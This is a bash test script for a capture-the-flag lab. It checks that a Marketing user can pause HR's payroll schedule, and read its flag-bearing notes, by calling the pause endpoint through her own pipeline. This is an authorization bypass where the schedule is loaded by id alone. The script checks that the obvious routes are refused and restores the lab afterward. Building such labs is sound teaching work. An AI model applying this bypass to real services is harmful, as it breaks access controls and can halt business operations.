#!/bin/bash
# Challenge 4, Wrong Schedule (F6). Pause checks the workspace of the pipeline
# in the path, then loads the schedule by id alone. The payroll schedule id is
# on the public status page, so Marketing can pause HR's payroll through its
# own pipeline. The schedule comes back with its notes.
. "$(dirname "$0")/../lib.sh"
MILA=$(login mila@hoppa.ctf "$MILA_PASSWORD")

req GET /api/v1/status
check_status 200 "the status page is public"
SCHED=$(jq -r '.schedules[] | select(.pipeline == "payroll") | .id' <<<"$BODY")
[ -n "$SCHED" ] && _ok "it lists the payroll schedule id" || _bad "it lists the payroll schedule id" "$BODY"
check_absent "$FLAG_04" "but not its notes"

req GET /api/v1/workspaces/marketing/pipelines "$MILA"
OWN=$(jq -r '.[] | select(.name == "campaign-weekly") | .id' <<<"$BODY")

# Control: the obvious routes are closed.
req GET /api/v1/workspaces/hr/pipelines "$MILA"
check_status 403 "mila cannot list hr pipelines"
req POST "/api/v1/workspaces/hr/pipelines/x/schedules/$SCHED/pause" "$MILA"
check_status 403 "pausing through hr is refused"
req POST "/api/v1/workspaces/marketing/pipelines/$OWN/schedules/$SCHED/run" "$MILA"
check_status 404 "run-now through her own pipeline does not find payroll"

# Exploit: pause through her own pipeline.
req POST "/api/v1/workspaces/marketing/pipelines/$OWN/schedules/$SCHED/pause" "$MILA"
check_status 200 "pausing payroll through campaign-weekly works"
check_jq .notes "Nightly payroll export. Do not pause during month close. Change ref $FLAG_04" "the response carries the schedule notes with the flag"
req GET /api/v1/status
check_jq ".schedules[] | select(.id == \"$SCHED\") | .status" paused "the status page shows payroll paused"

# Leave the lab as it was.
req POST "/api/v1/workspaces/marketing/pipelines/$OWN/schedules/$SCHED/resume" "$MILA"
check_jq .status active "payroll is resumed"
summary
